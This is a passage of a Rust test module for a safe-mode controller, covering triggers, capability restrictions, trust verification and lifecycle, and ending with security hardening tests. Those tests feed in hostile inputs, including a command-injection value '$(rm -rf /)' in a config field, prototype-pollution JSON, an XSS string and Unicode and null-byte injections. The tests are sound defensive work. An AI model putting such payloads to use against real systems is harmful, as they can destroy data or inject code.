        let reason = ctrl.evaluate_triggers(&flags, Some("1"), false);

        assert!(reason.is_none());
    }

    #[test]
    fn test_evaluate_triggers_does_not_trim_truthy_env_values() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();

        let reason = ctrl.evaluate_triggers(&flags, Some(" true "), false);

        assert!(reason.is_none());
    }

    #[test]
    fn test_evaluate_triggers_config_field() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, None, true);
        assert_eq!(reason, Some(SafeModeEntryReason::ConfigField));
    }

    #[test]
    fn test_evaluate_triggers_precedence_flag_over_env() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::safe_mode_only();
        let reason = ctrl.evaluate_triggers(&flags, Some("1"), true);
        // Explicit flag has highest priority.
        assert_eq!(reason, Some(SafeModeEntryReason::ExplicitFlag));
    }

    #[test]
    fn test_evaluate_triggers_precedence_env_over_config() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, Some("1"), true);
        assert_eq!(reason, Some(SafeModeEntryReason::EnvironmentVariable));
    }

    #[test]
    fn test_evaluate_triggers_none() {
        let ctrl = SafeModeController::with_default_config();
        let flags = OperationFlags::none();
        let reason = ctrl.evaluate_triggers(&flags, None, false);
        assert!(reason.is_none());
    }

    #[test]
    fn test_crash_loop_trigger_above_threshold() {
        let ctrl = SafeModeController::with_default_config();
        let reason = ctrl.check_crash_loop_trigger(3, 60);
        assert!(reason.is_some());
        if let Some(SafeModeEntryReason::CrashLoop {
            crash_count,
            window_secs,
        }) = reason
        {
            assert_eq!(crash_count, 3);
            assert_eq!(window_secs, 60);
        }
    }

    #[test]
    fn test_crash_loop_trigger_below_threshold() {
        let ctrl = SafeModeController::with_default_config();
        let reason = ctrl.check_crash_loop_trigger(2, 60);
        assert!(reason.is_none());
    }

    #[test]
    fn test_epoch_mismatch_trigger() {
        let ctrl = SafeModeController::with_default_config();
        let reason = ctrl.check_epoch_mismatch_trigger(10, 12);
        assert!(reason.is_some());
    }

    #[test]
    fn test_epoch_match_no_trigger() {
        let ctrl = SafeModeController::with_default_config();
        let reason = ctrl.check_epoch_mismatch_trigger(10, 10);
        assert!(reason.is_none());
    }

    // -- Deterministic capability computation --------------------------------

    #[test]
    fn test_compute_restricted_safe_mode() {
        let flags = OperationFlags::safe_mode_only();
        let caps = SafeModeController::compute_restricted_capabilities(&flags);
        assert_eq!(caps.len(), 6);
    }

    #[test]
    fn test_compute_restricted_read_only() {
        let flags = OperationFlags {
            safe_mode: false,
            degraded: false,
            read_only: true,
            no_network: false,
        };
        let caps = SafeModeController::compute_restricted_capabilities(&flags);
        assert_eq!(caps.len(), 1);
        assert!(caps.contains(&Capability::TrustLedgerWrites));
    }

    #[test]
    fn test_compute_restricted_no_network() {
        let flags = OperationFlags {
            safe_mode: false,
            degraded: false,
            read_only: false,
            no_network: true,
        };
        let caps = SafeModeController::compute_restricted_capabilities(&flags);
        assert_eq!(caps.len(), 1);
        assert!(caps.contains(&Capability::OutboundNetwork));
    }

    #[test]
    fn test_compute_restricted_degraded() {
        let flags = OperationFlags {
            safe_mode: false,
            degraded: true,
            read_only: false,
            no_network: false,
        };
        let caps = SafeModeController::compute_restricted_capabilities(&flags);
        assert_eq!(caps.len(), 2);
        assert!(caps.contains(&Capability::ExtensionLoading));
        assert!(caps.contains(&Capability::ScheduledTasks));
    }

    #[test]
    fn test_compute_restricted_none() {
        let flags = OperationFlags::none();
        let caps = SafeModeController::compute_restricted_capabilities(&flags);
        assert!(caps.is_empty());
    }

    #[test]
    fn test_compute_restricted_deterministic() {
        // INV-SMO-DETERMINISTIC: same flags => same result.
        let flags = OperationFlags {
            safe_mode: true,
            degraded: false,
            read_only: true,
            no_network: true,
        };
        let a = SafeModeController::compute_restricted_capabilities(&flags);
        let b = SafeModeController::compute_restricted_capabilities(&flags);
        assert_eq!(a, b);
    }

    // -- Trust re-verification tests ----------------------------------------

    #[test]
    fn test_verify_trust_state_pass() {
        let entries = vec!["entry1".to_string(), "entry2".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 95,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(receipt.pass);
        assert!(receipt.inconsistencies.is_empty());
        assert_eq!(receipt.disposition, DegradedDisposition::Normal);
        assert!(receipt.trust_proof_digest.starts_with("sha256:"));
    }

    #[test]
    fn test_verify_trust_state_empty_evidence() {
        let input = TrustVerificationInput {
            trust_state_hash: "sha256:abc".to_string(),
            evidence_entries: vec![],
            current_epoch: 100,
            last_evidence_epoch: 0,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(!receipt.pass);
        assert!(!receipt.inconsistencies.is_empty());
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::EmptyEvidenceLedger))
        );
    }

    #[test]
    fn test_verify_trust_state_empty_hash() {
        let input = TrustVerificationInput {
            trust_state_hash: String::new(),
            evidence_entries: vec!["entry1".to_string()],
            current_epoch: 100,
            last_evidence_epoch: 95,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(!receipt.pass);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::MissingTrustHash))
        );
    }

    #[test]
    fn test_verify_trust_state_hash_mismatch() {
        let input = TrustVerificationInput {
            trust_state_hash: "sha256:wrong".to_string(),
            evidence_entries: vec!["entry1".to_string()],
            current_epoch: 100,
            last_evidence_epoch: 95,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::TrustHashMismatch { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_empty_evidence_entry_fails_integrity() {
        let entries = vec![String::new(), "entry2".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 99,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };

        let receipt = SafeModeController::verify_trust_state(&input);

        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
        assert!(receipt.anomalies.iter().any(|a| matches!(
            a,
            AnomalyClassification::EvidenceIntegrityFailure { entry_index: 0, .. }
        )));
    }

    #[test]
    fn test_verify_trust_state_stale_frontier() {
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 200,
            last_evidence_epoch: 100,
            staleness_threshold: 50,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::StaleFrontier { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_zero_staleness_threshold_fails_closed() {
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 100,
            staleness_threshold: 0,
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };

        let receipt = SafeModeController::verify_trust_state(&input);

        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::StaleFrontier { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_stale_frontier_at_exact_boundary() {
        // Fail-closed: when age == threshold, evidence IS stale.
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 150,
            last_evidence_epoch: 100,
            staleness_threshold: 50, // age = 150 - 100 = 50 == threshold
            entry_reason: SafeModeEntryReason::ExplicitFlag,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(
            !receipt.pass,
            "at exact staleness boundary, evidence must be treated as stale (fail-closed)"
        );
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::StaleFrontier { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_crash_loop_entry() {
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 99,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::CrashLoop {
                crash_count: 5,
                window_secs: 60,
            },
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        // Crash loop anomaly added but evidence is valid → pass is false because anomaly present.
        assert!(!receipt.pass);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::CrashLoopDetected { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_epoch_mismatch_entry() {
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 99,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::EpochMismatch {
                local_epoch: 10,
                peer_epoch: 15,
            },
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };
        let receipt = SafeModeController::verify_trust_state(&input);
        assert!(!receipt.pass);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::EpochMismatch { .. }))
        );
    }

    #[test]
    fn test_verify_trust_state_trust_corruption_reason_fails_closed_even_with_valid_evidence() {
        let entries = vec!["entry1".to_string()];
        let hash = SafeModeController::compute_evidence_digest(&entries);
        let input = TrustVerificationInput {
            trust_state_hash: hash,
            evidence_entries: entries,
            current_epoch: 100,
            last_evidence_epoch: 99,
            staleness_threshold: 10,
            entry_reason: SafeModeEntryReason::TrustCorruption,
            timestamp: "2026-02-20T00:00:00Z".to_string(),
        };

        let receipt = SafeModeController::verify_trust_state(&input);

        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
        assert!(receipt.inconsistencies.is_empty());
    }

    // -- Event code constant tests ------------------------------------------

    #[test]
    fn test_event_codes_defined() {
        assert_eq!(SMO_001_SAFE_MODE_ACTIVATED, "SMO-001");
        assert_eq!(SMO_002_CAPABILITY_RESTRICTED, "SMO-002");
        assert_eq!(SMO_003_FLAG_CONFLICT, "SMO-003");
        assert_eq!(SMO_004_DEGRADED_STATE_ENTERED, "SMO-004");
        assert_eq!(SMO_005_SAFE_MODE_DEACTIVATED, "SMO-005");
    }

    // -- Invariant constant tests -------------------------------------------

    #[test]
    fn test_invariant_constants_defined() {
        assert_eq!(INV_SMO_DETERMINISTIC, "INV-SMO-DETERMINISTIC");
        assert_eq!(INV_SMO_RESTRICTED, "INV-SMO-RESTRICTED");
        assert_eq!(INV_SMO_FLAGPARSE, "INV-SMO-FLAGPARSE");
        assert_eq!(INV_SMO_RECOVERY, "INV-SMO-RECOVERY");
    }

    // -- Full lifecycle test ------------------------------------------------

    #[test]
    fn test_full_lifecycle() {
        let mut ctrl = SafeModeController::with_default_config();

        // Initially inactive.
        assert!(!ctrl.is_active());

        // Enter safe mode.
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:abc123",
            Vec::new(),
        );
        assert!(ctrl.is_active());

        // Capabilities are restricted.
        assert!(
            ctrl.check_capability(&Capability::ExtensionLoading)
                .is_err()
        );
        assert!(
            ctrl.check_capability(&Capability::TrustDelegations)
                .is_err()
        );

        // Receipt exists.
        assert!(ctrl.entry_receipt().is_some());

        // Try exit without confirmation -- denied.
        let bad_verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: false,
        };
        assert!(ctrl.exit_safe_mode(&bad_verification, "op", "ts").is_err());
        assert!(ctrl.is_active());

        // Exit with full verification.
        let good_verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        ctrl.exit_safe_mode(&good_verification, "operator-1", "2026-02-20T11:00:00Z")
            .expect("should succeed");
        assert!(!ctrl.is_active());

        // Capabilities restored.
        assert!(ctrl.check_capability(&Capability::ExtensionLoading).is_ok());
    }

    #[test]
    fn test_drill_trust_corruption() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::TrustCorruption,
            "2026-02-20T10:00:00Z",
            "sha256:corrupted",
            vec![
                "missing evidence entry 42".to_string(),
                "hash chain break at position 17".to_string(),
            ],
        );
        assert!(ctrl.is_active());
        let receipt = ctrl.entry_receipt().expect("should have receipt");
        assert!(!receipt.pass);
        assert_eq!(receipt.inconsistencies.len(), 2);
    }

    #[test]
    fn test_drill_crash_loop() {
        let mut ctrl = SafeModeController::with_default_config();
        let trigger = ctrl.check_crash_loop_trigger(5, 60);
        assert!(trigger.is_some());
        ctrl.enter_degraded_state(
            trigger.expect("trigger should exist"),
            "2026-02-20T10:00:00Z",
        );
        assert!(ctrl.is_active());
        assert!(
            ctrl.events()
                .iter()
                .any(|e| e.code == SMO_004_DEGRADED_STATE_ENTERED)
        );
    }

    #[test]
    fn test_drill_epoch_mismatch() {
        let mut ctrl = SafeModeController::with_default_config();
        let trigger = ctrl.check_epoch_mismatch_trigger(10, 15);
        assert!(trigger.is_some());
        ctrl.enter_safe_mode(
            trigger.unwrap(),
            "2026-02-20T10:00:00Z",
            "sha256:epoch-state",
            Vec::new(),
        );
        assert!(ctrl.is_active());
        if let Some(SafeModeEntryReason::EpochMismatch {
            local_epoch,
            peer_epoch,
        }) = ctrl.entry_reason()
        {
            assert_eq!(*local_epoch, 10);
            assert_eq!(*peer_epoch, 15);
        } else {
            unreachable!("expected epoch mismatch reason");
        }
        let receipt = ctrl
            .entry_receipt()
            .expect("epoch mismatch should emit receipt");
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
        assert!(
            receipt
                .anomalies
                .iter()
                .any(|a| matches!(a, AnomalyClassification::EpochMismatch { .. }))
        );
    }

    #[test]
    fn test_set_unresolved_incidents() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.set_unresolved_incidents(5);
        ctrl.enter_safe_mode(SafeModeEntryReason::ExplicitFlag, "ts", "hash", Vec::new());
        let status = ctrl.status("ts");
        assert_eq!(status.unresolved_incidents, 5);
    }

    #[test]
    fn test_config_accessor() {
        let ctrl = SafeModeController::with_default_config();
        assert_eq!(ctrl.config().crash_loop_threshold, 3);
    }

    #[test]
    fn test_flags_accessor() {
        let ctrl = SafeModeController::with_default_config();
        assert_eq!(*ctrl.flags(), OperationFlags::none());
    }

    // -- Duration parsing tests ----------------------------------------------

    #[test]
    fn test_parse_duration_between_valid() {
        let duration =
            parse_duration_between("2026-02-20T10:00:00Z", "2026-02-20T11:00:00Z").expect("parse");
        assert_eq!(duration, 3600);
    }

    #[test]
    fn test_parse_duration_between_same_timestamp() {
        let duration =
            parse_duration_between("2026-02-20T10:00:00Z", "2026-02-20T10:00:00Z").expect("parse");
        assert_eq!(duration, 0);
    }

    #[test]
    fn test_parse_duration_between_negative_clamps_to_zero() {
        let duration =
            parse_duration_between("2026-02-20T11:00:00Z", "2026-02-20T10:00:00Z").expect("parse");
        assert_eq!(duration, 0);
    }

    #[test]
    fn test_parse_duration_between_invalid_returns_none() {
        assert!(parse_duration_between("not-a-date", "2026-02-20T10:00:00Z").is_none());
        assert!(parse_duration_between("2026-02-20T10:00:00Z", "bad").is_none());
    }

    #[test]
    fn test_status_duration_computed_correctly() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let status = ctrl.status("2026-02-20T10:30:00Z");
        assert_eq!(status.duration_seconds, 1800);
    }

    // -- Disposition tests ---------------------------------------------------

    #[test]
    fn test_disposition_normal_on_clean_receipt() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        assert_eq!(receipt.disposition, DegradedDisposition::Normal);
    }

    #[test]
    fn test_disposition_fail_closed_on_integrity_failure() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::TrustCorruption,
            "sha256:abc",
            Vec::new(),
            vec![AnomalyClassification::TrustHashMismatch {
                expected: "sha256:aaa".to_string(),
                actual: "sha256:bbb".to_string(),
            }],
        );
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
    }

    #[test]
    fn test_disposition_widen_uncertainty_on_stale_frontier() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            vec![AnomalyClassification::StaleFrontier {
                last_epoch: 50,
                current_epoch: 200,
            }],
        );
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
    }

    #[test]
    fn test_disposition_widen_uncertainty_on_unclassified_inconsistency() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            vec!["unexpected mismatch".to_string()],
            Vec::new(),
        );
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);
    }

    #[test]
    fn test_disposition_fail_closed_on_trust_corruption_reason_without_details() {
        let receipt = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::TrustCorruption,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        assert!(!receipt.pass);
        assert_eq!(receipt.disposition, DegradedDisposition::FailClosed);
    }

    // -- Trust proof digest tests --------------------------------------------

    #[test]
    fn test_trust_proof_digest_deterministic() {
        let r1 = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        let r2 = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        assert_eq!(r1.trust_proof_digest, r2.trust_proof_digest);
    }

    #[test]
    fn test_trust_proof_digest_changes_with_input() {
        let r1 = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:abc",
            Vec::new(),
            Vec::new(),
        );
        let r2 = SafeModeEntryReceipt::new(
            "2026-02-20T00:00:00Z",
            SafeModeEntryReason::ExplicitFlag,
            "sha256:xyz",
            Vec::new(),
            Vec::new(),
        );
        assert_ne!(r1.trust_proof_digest, r2.trust_proof_digest);
    }

    #[test]
    fn test_exit_emits_clearance_event() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-02-20T10:00:00Z",
            "sha256:test",
            Vec::new(),
        );
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        ctrl.exit_safe_mode(&verification, "operator-1", "2026-02-20T11:00:00Z")
            .expect("should succeed");
        assert!(
            ctrl.events()
                .iter()
                .any(|e| e.code == SMO_007_EXIT_CLEARANCE)
        );
    }

    #[test]
    fn test_compute_evidence_digest_deterministic() {
        let entries = vec!["a".to_string(), "b".to_string()];
        let d1 = SafeModeController::compute_evidence_digest(&entries);
        let d2 = SafeModeController::compute_evidence_digest(&entries);
        assert_eq!(d1, d2);
        assert!(d1.starts_with("sha256:"));
    }

    #[test]
    fn exit_safe_mode_rejects_when_not_active() {
        // Regression: exit_safe_mode() lacked a state guard checking self.active,
        // allowing "exit" of safe mode that was never entered.
        let mut ctrl = SafeModeController::with_default_config();
        assert!(!ctrl.is_active());
        let verification = ExitVerification {
            trust_state_consistent: true,
            no_unresolved_incidents: true,
            evidence_ledger_intact: true,
            operator_confirmed: true,
        };
        let result = ctrl.exit_safe_mode(&verification, "op", "ts");
        assert!(
            result.is_err(),
            "exit_safe_mode should fail when not active"
        );
        let err = result.expect_err("should fail");
        assert!(
            err.to_string().contains("not active"),
            "error should mention 'not active': {err}"
        );
    }

    // -- Negative-path Security Tests ---------------------------------------
    // Added 2026-04-17: Comprehensive security hardening tests

    #[test]
    fn test_security_unicode_injection_in_flag_parsing() {
        use crate::security::constant_time;

        // BiDi override + zero-width characters in flag names
        let malicious_args = vec![
            "\u{202E}--safe-mode\u{202D}",         // BiDi override
            "--safe-mode\u{200B}\u{200C}\u{200D}", // Zero-width chars
            "--safe-\u{FEFF}mode",                 // Zero-width no-break space
            "--\u{200E}degraded\u{200F}",          // LTR/RTL marks
        ];

        for arg in malicious_args {
            let result = OperationFlags::parse_args(&[arg]);
            assert!(
                result.is_err(),
                "Should reject Unicode injection in flag: {}",
                arg
            );

            if let Err(SafeModeError::UnknownFlag { flag, .. }) = result {
                // Ensure error message doesn't contain injected Unicode
                assert!(
                    !constant_time::ct_eq_bytes(flag.as_bytes(), b"--safe-mode"),
                    "Flag parsing vulnerable to Unicode normalization"
                );
            }
        }
    }

    #[test]
    fn test_security_memory_exhaustion_through_flag_repetition() {
        // Attempt to exhaust memory through massive flag repetition
        let mut large_args = Vec::new();
        for _ in 0..100_000 {
            large_args.push("--safe-mode");
            large_args.push("--degraded");
            large_args.push("--read-only");
        }

        // Should either reject gracefully or handle bounded parsing
        let result = OperationFlags::parse_args(&large_args);
        match result {
            Ok(flags) => {
                // If accepted, verify flags are still correct
                assert!(flags.safe_mode);
                assert!(flags.degraded);
                assert!(flags.read_only);
            }
            Err(_) => {
                // Graceful rejection is also acceptable
            }
        }
        // Test should complete without OOM or infinite loop
    }

    #[test]
    fn test_security_capability_restriction_bypass_attempts() {
        let mut ctrl = SafeModeController::with_default_config();
        ctrl.enter_safe_mode(
            SafeModeEntryReason::ExplicitFlag,
            "2026-04-17T10:00:00Z",
            "sha256:secure",
            Vec::new(),
        );

        // All capabilities should be restricted
        for capability in Capability::all() {
            let result = ctrl.check_capability(&capability);
            assert!(
                result.is_err(),
                "Capability {:?} should be restricted in safe mode",
                capability
            );

            if let Err(SafeModeError::CapabilityRestricted {
                capability: cap, ..
            }) = result
            {
                assert_eq!(cap, capability, "Error should reference correct capability");
            }
        }

        // Verify restriction persists across multiple checks
        for _ in 0..1000 {
            assert!(
                ctrl.check_capability(&Capability::ExtensionLoading)
                    .is_err(),
                "Restriction should persist across repeated checks"
            );
        }
    }

    #[test]
    fn test_security_config_corruption_detection() {
        use crate::security::constant_time;

        // Test malformed JSON with injection attempts
        let malicious_configs = vec![
            r#"{"safe_mode": true, "__proto__": {"polluted": "yes"}}"#, // Prototype pollution
            r#"{"safe_mode": true, "crash_loop_threshold": 18446744073709551615}"#, // u64::MAX
            r#"{"safe_mode": true, "env_var_name": "\u{0000}FRANKEN_SAFE_MODE"}"#, // Null injection
            r#"{"safe_mode": true, "env_var_name": "$(rm -rf /)"}"#,    // Command injection
        ];

        for malicious_json in malicious_configs {
            let result: Result<SafeModeConfig, _> = serde_json::from_str(malicious_json);

            if let Ok(config) = result {
                // If parsing succeeded, verify security properties
                assert!(
                    config.crash_loop_threshold < 1000000,
                    "Threshold should be bounded to prevent DoS"
                );
                assert!(
                    !config.env_var_name.contains('\0'),
                    "Environment variable name should not contain null bytes"
                );
                assert!(
                    constant_time::ct_eq_bytes(
                        config.env_var_name.as_bytes(),
                        b"FRANKEN_SAFE_MODE"
                    ) || config
                        .env_var_name
                        .chars()
                        .all(|c| c.is_alphanumeric() || c == '_'),
                    "Environment variable name should be sanitized"
                );
            }
        }
    }

    #[test]
    fn test_security_entry_receipt_verification_bypass() {
        use crate::security::constant_time;

        // Attempt to forge receipts with malicious data
        let receipt = SafeModeEntryReceipt::new(
            "2026-04-17T10:00:00Z\u{0000}FORGED", // Null injection in timestamp
            SafeModeEntryReason::TrustCorruption,
            "sha256:fake\nsha256:real", // Newline injection in hash
            vec!["legit issue".to_string(), "\u{202E}hidden".to_string()], // BiDi in inconsistencies
            vec![],
        );

        // Verify receipt properties are preserved securely. Plain
        // inconsistencies (without a trust-hash or evidence-integrity
        // anomaly) map to WidenUncertainty by design; FailClosed is reserved
        // for the integrity-anomaly classifications.
        assert!(!receipt.pass, "Receipt with inconsistencies should fail");
        assert_eq!(receipt.disposition, DegradedDisposition::WidenUncertainty);

        // JSON serialization should be safe
        let json_result = receipt.to_json();
        assert!(json_result.is_ok(), "JSON serialization should not fail");

        if let Ok(json) = json_result {
            // Field content is opaque and preserved verbatim; the JSON-level
            // guarantee is that control characters are escaped so the
            // injected bytes cannot corrupt the document structure.
            assert!(
                json.contains("\\u0000"),
                "NUL must be escaped inside the string literal"
            );
            assert!(!json.contains('\0'), "raw NUL must never appear");
            // Pretty-printed JSON legitimately contains STRUCTURAL newlines;
            // the injected newline inside the hash payload must appear in
            // escaped form so it cannot split the string value.
            assert!(
                json.contains("sha256:fake\\nsha256:real"),
                "the injected newline must be escaped inside the hash string"
            );
        }

        // Constant-time comparison of trust hashes should be used
        assert!(
            !constant_time::ct_eq_bytes(receipt.trust_state_hash.as_bytes(), b"sha256:real"),
            "Hash comparison should not extract injected content"
        );
    }

    #[test]
    fn test_security_entry_reason_manipulation() {
        // Test arithmetic overflow in crash loop counters
        let crash_reason = SafeModeEntryReason::CrashLoop {
            crash_count: u32::MAX,
            window_secs: u64::MAX,
        };

        // Display should handle overflow gracefully
        let display_str = format!("{}", crash_reason);
        assert!(
            display_str.contains("crash_loop"),
            "Display should show crash_loop type"
        );

        // JSON serialization should preserve exact values
        let json = serde_json::to_string(&crash_reason).expect("serialize");
        let parsed: SafeModeEntryReason = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(
            crash_reason, parsed,
            "Serialization should preserve values exactly"
        );

        // Test epoch mismatch with extreme values
        let epoch_reason = SafeModeEntryReason::EpochMismatch {
            local_epoch: u64::MAX,
            peer_epoch: u64::MAX,
        };

        let epoch_display = format!("{}", epoch_reason);
        assert!(
            epoch_display.contains("epoch_mismatch"),
            "Display should show epoch_mismatch type"
        );
    }

    #[test]
    fn test_security_json_serialization_injection() {
        use std::collections::HashMap;

        // Test serialization of structures with injection attempts
        let status = SafeModeStatus {
            safe_mode_active: true,
            entry_reason: Some(SafeModeEntryReason::TrustCorruption),
            entry_timestamp: Some("2026-04-17T10:00:00Z\";alert('xss');//".to_string()), // JS injection
            duration_seconds: 0,
            suspended_capabilities: Capability::all()
                .iter()
                .map(|c| c.label().to_string())
                .collect(),
            trust_state_hash: None,
            unresolved_incidents: 0,
            active_flags: Vec::new(),
        };

        // JSON serialization escapes what RFC 8259 requires: the embedded
        // double quote must be escaped so the payload cannot break out of
        // its string literal. JSON does NOT HTML-escape content — neutering
        // `alert('xss')` is the rendering consumer's contract, and the
        // payload must survive verbatim inside the (escaped) string.
        let json = status.to_json().expect("serialization should succeed");
        assert!(
            json.contains("\\\";alert('xss');//"),
            "quote must be escaped so the payload stays inside its string literal"
        );
        assert!(
            !json.contains("Z\";alert"),
            "raw unescaped quote must never appear"
        );

        // Roundtrip should preserve structure but escape content
        let parsed: SafeModeStatus =
            serde_json::from_str(&json).expect("deserialization should succeed");
        assert_eq!(status.safe_mode_active, parsed.safe_mode_active);
        assert_eq!(status.entry_reason, parsed.entry_reason);
        assert_eq!(
            status.suspended_capabilities.len(),
            parsed.suspended_capabilities.len()
        );
    }

    #[test]
    fn test_security_concurrent_safe_mode_access() {
        use std::sync::{Arc, Mutex};
        use std::thread;

        let ctrl = Arc::new(Mutex::new(SafeModeController::with_default_config()));
        let mut handles = vec![];

        // Spawn multiple threads trying to manipulate safe mode state
        for i in 0..10 {
            let ctrl_clone = Arc::clone(&ctrl);
            let handle = thread::spawn(move || {
                let mut locked_ctrl = crate::lock_utils::try_lock(
                    ctrl_clone.as_ref(),
                    "safe mode concurrent controller",
                )
                .expect("safe mode controller lock should not be poisoned");

                if i % 2 == 0 {
                    // Even threads try to enter safe mode
                    locked_ctrl.enter_safe_mode(
